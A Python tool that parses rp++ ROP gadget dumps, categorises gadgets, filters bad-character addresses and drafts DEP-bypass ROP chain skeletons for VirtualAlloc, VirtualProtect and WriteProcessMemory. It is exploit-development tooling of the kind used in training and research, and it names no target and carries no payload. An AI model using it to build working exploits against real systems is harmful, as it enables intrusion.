#!/usr/bin/env python3
"""
rp_parse.py - organize rp++ gadget output and draft ROP skeletons.

Like mona's rop suggestions, but for rp++ (0vercl0k/rp) output. It parses the
gadget dump, buckets gadgets by what they DO (pop / mov / xchg / neg / pushad /
jmp esp / ...), flags bad-char addresses and `retn N` stack adjusts, and drafts
call frames for VirtualAlloc, VirtualProtect (pushad technique) and
WriteProcessMemory (manual frame) - filled in with the cleanest gadgets it found.

    python3 rp_parse.py rp-libspp.dll-rop.txt
    python3 rp_parse.py rp.txt --bad-bytes 00,0a,0d,25,26,3d
    python3 rp_parse.py rp.txt --api vprotect --out libspp

rp++ already filters addresses when you pass it --bad-bytes; pass --bad-bytes
here too and the skeleton builder will construct null-containing constants
(0x40, 0x1000, ...) with neg/dec tricks that dodge your bad bytes.
"""
import argparse, re, sys
from collections import defaultdict

REGS = ("eax", "ebx", "ecx", "edx", "esi", "edi", "ebp", "esp")
LINE_RE = re.compile(r'^\s*(0x[0-9a-fA-F]+)\s*:\s*(.*?)\s*\(\s*\d+\s+found\s*\)\s*$')


def norm(instr):
    s = instr.strip().lower()
    s = re.sub(r'\b(dword|word|byte|ptr)\b', ' ', s)
    s = re.sub(r'\s+', ' ', s).strip()
    s = re.sub(r'\s*,\s*', ', ', s)
    s = re.sub(r'\[\s*', '[', s)
    s = re.sub(r'\s*\]', ']', s)
    return s


class Gadget:
    __slots__ = ("addr", "hx", "instrs", "tail", "adjust", "raw")

    def __init__(self, addr, instrs, raw):
        self.addr = addr
        self.hx = "0x%08x" % addr
        self.instrs = instrs
        self.raw = raw
        self.tail = instrs[-1] if instrs else ""
        m = re.match(r'^retn?(?:\s+(0x[0-9a-f]+))?$', self.tail)
        if m:
            self.adjust = int(m.group(1), 16) if m.group(1) else 0
        else:
            self.adjust = None          # ends in a branch (jmp/call reg), not ret

    @property
    def nbody(self):
        return len(self.instrs) - 1

    def text(self):
        return " ; ".join(self.instrs)


def parse(path):
    gadgets = []
    with open(path, "r", errors="replace") as f:
        for line in f:
            m = LINE_RE.match(line)
            if not m:
                continue
            addr = int(m.group(1), 16)
            body = m.group(2).rstrip(" ;")
            instrs = [norm(p) for p in body.split(" ; ") if p.strip()]
            if instrs:
                gadgets.append(Gadget(addr, instrs, body))
    return gadgets


def addr_bytes(a):
    return [(a >> (8 * i)) & 0xFF for i in range(4)]


def has_badchar(a, badset):
    return any(b in badset for b in addr_bytes(a))


# ---------------------------------------------------------------- categorize
def categorize(gadgets, badset):
    cats = defaultdict(list)

    def add(key, g):
        cats[key].append(g)

    rx = {
        "pop":   re.compile(r'^pop (e[a-z]{2})$'),
        "push":  re.compile(r'^push (e[a-z]{2})$'),
        "xchg":  re.compile(r'^xchg (e[a-z]{2}), (e[a-z]{2})$'),
        "deref": re.compile(r'^mov (e[a-z]{2}), \[(e[a-z]{2})\]$'),
        "write": re.compile(r'^mov \[(e[a-z]{2})\], (e[a-z]{2})$'),
        "movrr": re.compile(r'^mov (e[a-z]{2}), (e[a-z]{2})$'),
        "neg":   re.compile(r'^neg (e[a-z]{2})$'),
        "incdec":re.compile(r'^(inc|dec) (e[a-z]{2})$'),
        "arith": re.compile(r'^(add|sub|xor|and|or) (e[a-z]{2}), (e[a-z]{2}|0x[0-9a-f]+)$'),
        "espadd":re.compile(r'^add esp, (0x[0-9a-f]+)$'),
    }

    for g in gadgets:
        if badset and has_badchar(g.addr, badset):
            add("_badchar", g)
            continue

        # return-to-stack gadgets (tail is a branch to esp, or push esp + ret)
        if g.tail in ("jmp esp", "call esp"):
            add("jmp/call esp", g)
        if g.adjust is None:
            # ends in some other branch; only esp ones are useful, handled above
            continue

        body = g.instrs[:-1]
        if not body:
            add("ret (ROP NOP)", g)       # bare ret / retn N
            continue
        if body == ["pushad"] or body == ["pusha"]:
            add("pushad", g)
        if len(body) == 2 and rx["pop"].match(body[0]) and rx["pop"].match(body[1]):
            add("pop pop ret (SEH)", g)

        for ins in body:
            m = rx["pop"].match(ins)
            if m: add("pop %s" % m.group(1), g)
            m = rx["push"].match(ins)
            if m and ins == "push esp": add("push esp # ret", g)
            m = rx["xchg"].match(ins)
            if m:
                a, b = sorted([m.group(1), m.group(2)])
                add("xchg %s,%s" % (a, b), g)
            m = rx["deref"].match(ins)
            if m: add("deref -> %s" % m.group(1), g)
            m = rx["write"].match(ins)
            if m: add("write [%s] = %s" % (m.group(1), m.group(2)), g)
            m = rx["movrr"].match(ins)
            if m: add("mov %s <- %s" % (m.group(1), m.group(2)), g)
            m = rx["neg"].match(ins)
            if m: add("neg %s" % m.group(1), g)
            m = rx["incdec"].match(ins)
            if m: add("%s %s" % (m.group(1), m.group(2)), g)
            m = rx["arith"].match(ins)
            if m: add("%s %s,%s" % (m.group(1), m.group(2), m.group(3)), g)
            m = rx["espadd"].match(ins)
            if m: add("stack-pivot (add esp,%s)" % m.group(1), g)
            if ins == "pop esp":
                add("stack-pivot (pop esp)", g)

    # cleanest first within each bucket
    for k in cats:
        cats[k].sort(key=lambda g: (g.nbody, g.adjust if g.adjust is not None else 99, g.addr))
    return cats


def best(cats, key):
    """Cleanest gadget in a bucket, or None."""
    lst = cats.get(key)
    return lst[0] if lst else None


def best_xchg(cats, r1, r2):
    a, b = sorted([r1, r2])
    return best(cats, "xchg %s,%s" % (a, b))


def pack_line(g, comment):
    if g:
        return 'ropchain += pack("<L", %s)   # %s' % (g.hx, comment)
    return 'ropchain += pack("<L", 0x????????)   # %s   [GADGET NOT FOUND]' % comment


# ------------------------------------------------------------- value builder
def _bytes_clean(v, badset):
    return not any(b in badset for b in addr_bytes(v & 0xFFFFFFFF))


def build_value(target, badset):
    """Return (pop_value, ops). ops is [] for a direct pop, or ['neg'] /
    ['neg','dec'] / ['neg','inc'] applied after the pop. (None, None) if none."""
    t = target & 0xFFFFFFFF
    if _bytes_clean(t, badset):
        return t, []
    if _bytes_clean((-t) & 0xFFFFFFFF, badset):
        return (-t) & 0xFFFFFFFF, ["neg"]
    if _bytes_clean((-(t + 1)) & 0xFFFFFFFF, badset):
        return (-(t + 1)) & 0xFFFFFFFF, ["neg", "dec"]
    if _bytes_clean((-(t - 1)) & 0xFFFFFFFF, badset):
        return (-(t - 1)) & 0xFFFFFFFF, ["neg", "inc"]
    return None, None


# ------------------------------------------------------------------ skeletons
def g_or_todo(g):
    return g.hx if g else "0x????????"


def pushad_frame(cats, badset, api):
    """api: 'valloc' or 'vprotect'."""
    if api == "valloc":
        name = "VirtualAlloc"
        edx = ("flAllocationType", 0x1000)
        ecx = ("flProtect", 0x40)
        ecx_is_ptr = False
    else:
        name = "VirtualProtect"
        edx = ("flNewProtect", 0x40)
        ecx = ("lpflOldProtect (writable ptr)", None)
        ecx_is_ptr = True

    out = []
    out.append("# " + "=" * 70)
    out.append("# %s  via pushad call frame" % name)
    out.append("# " + "=" * 70)
    out.append("# After pushad lays EDI,ESI,EBP,ESP,EBX,EDX,ECX,EAX and two rets fire,")
    out.append("# %s runs with:  arg1=ESP(lpAddress)  arg2=EBX  arg3=EDX  arg4=ECX" % name)
    out.append("#")
    out.append("# set the 8 registers, then pushad:")
    out.append("")

    def reg_line(reg, label, value, is_ptr=False):
        out.append("# --- %s = %s ---" % (reg.upper(), label))
        if value is None:                       # a pointer the user supplies
            out.append(pack_line(best(cats, "pop %s" % reg), "pop %s ; ret" % reg))
            out.append('ropchain += pack("<L", 0x????????)   # %s' % label)
            out.append("")
            return
        popv, ops = build_value(value, badset)
        if popv is None:
            out.append("# 0x%x has badchars and no simple neg/dec form - build via add/xor" % value)
            out.append("")
            return
        if not ops:                             # clean value: pop straight into reg
            out.append(pack_line(best(cats, "pop %s" % reg), "pop %s ; ret" % reg))
            out.append('ropchain += pack("<L", 0x%08x)   # %s = 0x%x' % (popv, reg.upper(), value))
        else:                                   # build in EAX (has the neg/dec), then move
            out.append(pack_line(best(cats, "pop eax"), "pop eax ; ret"))
            out.append('ropchain += pack("<L", 0x%08x)   # eax start value' % popv)
            for op in ops:
                out.append(pack_line(best(cats, "%s eax" % op), "%s eax ; ret" % op))
            if reg != "eax":
                out.append(pack_line(best_xchg(cats, "eax", reg),
                                     "xchg eax, %s ; ret   # -> %s = 0x%x" % (reg, reg.upper(), value)))
        out.append("")

    # EDI = ROP NOP (a bare ret)
    ropnop = best(cats, "ret (ROP NOP)")
    popedi = best(cats, "pop edi")
    out.append("# --- EDI = ROP NOP (ret) ---")
    out.append('ropchain += pack("<L", %s)   # pop edi ; ret' % g_or_todo(popedi))
    out.append('ropchain += pack("<L", %s)   # a bare ret (ROP NOP)' % g_or_todo(ropnop))
    out.append("")
    # ESI = function address (resolved at runtime)
    popesi = best(cats, "pop esi")
    out.append("# --- ESI = %s (resolve at RUNTIME; don't hardcode) ---" % name)
    out.append("#   read a module IAT slot -> mov eax,[eax] -> add offset, land result in ESI")
    out.append("#   (e.g. push eax ; pop esi,  or  xchg eax,esi,  or  pop esi ; ret @ %s)"
               % (popesi.hx if popesi else "none"))
    out.append("")
    # EBP = return address -> jump back to the stack / shellcode
    jesp = best(cats, "jmp/call esp") or best(cats, "push esp # ret")
    popebp = best(cats, "pop ebp")
    out.append("# --- EBP = return address (lands on shellcode after the call) ---")
    out.append('ropchain += pack("<L", %s)   # pop ebp ; ret' % g_or_todo(popebp))
    out.append('ropchain += pack("<L", %s)   # jmp esp / push esp # ret -> back to stack'
               % g_or_todo(jesp))
    out.append("")
    reg_line("ebx", "dwSize", 1)
    reg_line("edx", edx[0], edx[1])
    reg_line("ecx", ecx[0], ecx[1], ecx_is_ptr)
    # EAX = landing pad (NOPs)
    popeax = best(cats, "pop eax")
    out.append("# --- EAX = landing pad (NOPs, push esp#ret lands here) ---")
    out.append('ropchain += pack("<L", %s)   # pop eax ; ret' % g_or_todo(popeax))
    out.append('ropchain += pack("<L", 0x90909090)  # 4 NOPs')
    out.append("")
    pushad = best(cats, "pushad")
    out.append('ropchain += pack("<L", %s)   # pushad ; ret   <-- fires the call'
               % g_or_todo(pushad))
    out.append("# then: NOP pad + shellcode")
    return "\n".join(out)


def wpm_frame(cats, badset):
    out = []
    out.append("# " + "=" * 70)
    out.append("# WriteProcessMemory  via MANUAL frame  (pushad does NOT fit - arg1 is a")
    out.append("# process handle, but pushad forces arg1 = ESP). Build the frame as literals.")
    out.append("# " + "=" * 70)
    out.append("# WriteProcessMemory(hProcess=-1, lpBaseAddress=<codecave RX>,")
    out.append("#                    lpBuffer=<shellcode on stack>, nSize=<len>,")
    out.append("#                    lpNumberOfBytesWritten=<writable addr>)")
    out.append("#")
    out.append("# Idea: copy shellcode into an executable code cave, then return into it -")
    out.append("# DEP never applies because the cave is already executable.")
    out.append("#")
    out.append("# Lay this on the stack right where EIP lands after you resolve WPM into it:")
    out.append("#   [ WriteProcessMemory ]   resolve at runtime into this slot")
    out.append("#   [ return -> codecave ]   where execution goes after the copy")
    out.append("#   [ hProcess   = -1    ]   0xffffffff  (all 0xFF - usually badchar-free)")
    out.append("#   [ lpBaseAddress      ]   code cave addr (RX section of a non-ASLR module)")
    out.append("#   [ lpBuffer           ]   ptr to shellcode on the stack (compute from ESP)")
    out.append("#   [ nSize              ]   shellcode length")
    out.append("#   [ lpNumberOfBytesWritten ] any writable address")
    out.append("")
    # helpful gadgets
    hint = [
        ("pop eax", "load WPM ptr / scratch"),
        ("pop ebx", "build args"),
        ("pop ecx", "build args"),
        ("pop edx", "build args"),
        ("push esp # ret", "capture ESP to compute lpBuffer"),
        ("jmp/call esp", "return-to-stack"),
        ("write [eax] = ebx", "write-what-where to place computed slots"),
    ]
    out.append("# gadgets in this dump that help build the frame:")
    for k, why in hint:
        g = best(cats, k)
        # write bucket keys vary; fall back to any write gadget
        if g is None and k.startswith("write"):
            for kk in cats:
                if kk.startswith("write "):
                    g = best(cats, kk); k = kk; break
        out.append("#   %-22s %s   (%s)" % (k, g.hx if g else "NOT FOUND", why))
    out.append("#")
    pv, ops = build_value(0xFFFFFFFF, badset)
    if not ops:
        out.append("# hProcess = -1 (0xffffffff): badchar-free, pop it straight in.")
    else:
        out.append("# hProcess = -1 (0xffffffff): pop 0x%08x then %s." % (pv, " then ".join(ops)))
    return "\n".join(out)


# ----------------------------------------------------------------------- main
def report_categories(cats, max_per, out):
    order = (["pop %s" % r for r in REGS] +
             ["pop pop ret (SEH)", "pushad", "jmp/call esp", "push esp # ret",
              "ret (ROP NOP)"] +
             sorted(k for k in cats if k.startswith("deref ")) +
             sorted(k for k in cats if k.startswith("xchg ")) +
             sorted(k for k in cats if k.startswith("neg ")) +
             sorted(k for k in cats if k.startswith(("inc ", "dec "))) +
             sorted(k for k in cats if k.startswith(("add ", "sub ", "xor ", "and ", "or "))) +
             sorted(k for k in cats if k.startswith("mov ")) +
             sorted(k for k in cats if k.startswith("write ")) +
             sorted(k for k in cats if k.startswith("stack-pivot")))
    seen = set()
    for key in order:
        if key in seen or key not in cats:
            continue
        seen.add(key)
        lst = cats[key]
        out.append("")
        out.append("=== %s  (%d) ===" % (key, len(lst)))
        for g in lst[:max_per]:
            flags = []
            if g.adjust:
                flags.append("retn 0x%x" % g.adjust)
            if g.nbody > 1:
                flags.append("sidefx")
            tag = ("  [" + ", ".join(flags) + "]") if flags else ""
            out.append("  %s : %s%s" % (g.hx, g.text(), tag))


def main():
    ap = argparse.ArgumentParser(description="Organize rp++ output and draft ROP skeletons.")
    ap.add_argument("file", help="rp++ output .txt")
    ap.add_argument("--bad-bytes", default="",
                    help="comma/space hex, e.g. 00,0a,0d,25,26,3d (drops badchar addrs + steers value building)")
    ap.add_argument("--api", default="all",
                    choices=["all", "valloc", "vprotect", "wpm", "none"],
                    help="which skeleton(s) to draft (default all)")
    ap.add_argument("--max", type=int, default=12, help="max gadgets shown per category")
    ap.add_argument("--out", default="", help="prefix: write <p>-categorized.txt and <p>-skeleton.py")
    a = ap.parse_args()

    badset = set()
    for tok in re.split(r'[,\s]+', a.bad_bytes.strip()):
        if tok:
            badset.add(int(tok.replace("\\x", "").replace("0x", ""), 16))

    gadgets = parse(a.file)
    if not gadgets:
        sys.exit("No gadgets parsed - is this an rp++ output file?")
    cats = categorize(gadgets, badset)

    cat_lines = ["rp_parse: %d gadgets parsed from %s" % (len(gadgets), a.file)]
    if badset:
        nbad = len(cats.get("_badchar", []))
        cat_lines.append("bad bytes: %s   (%d gadgets dropped for badchar addresses)" %
                         (" ".join("%02x" % b for b in sorted(badset)), nbad))
    report_categories(cats, a.max, cat_lines)
    cat_text = "\n".join(cat_lines)

    skel = []
    if a.api in ("all", "valloc"):
        skel.append(pushad_frame(cats, badset, "valloc"))
    if a.api in ("all", "vprotect"):
        skel.append(pushad_frame(cats, badset, "vprotect"))
    if a.api in ("all", "wpm"):
        skel.append(wpm_frame(cats, badset))
    skel_text = ('from struct import pack\n\nropchain = b""\n\n' +
                 "\n\n".join(skel)) if skel else ""

    if a.out:
        with open(a.out + "-categorized.txt", "w") as f:
            f.write(cat_text + "\n")
        if skel_text:
            with open(a.out + "-skeleton.py", "w") as f:
                f.write(skel_text + "\n")
        print("wrote %s-categorized.txt" % a.out +
              ("" if not skel_text else " and %s-skeleton.py" % a.out))
    else:
        print(cat_text)
        if skel_text:
            print("\n\n" + "#" * 74 + "\n# ROP SKELETON(S)\n" + "#" * 74 + "\n")
            print(skel_text)


if __name__ == "__main__":
    main()
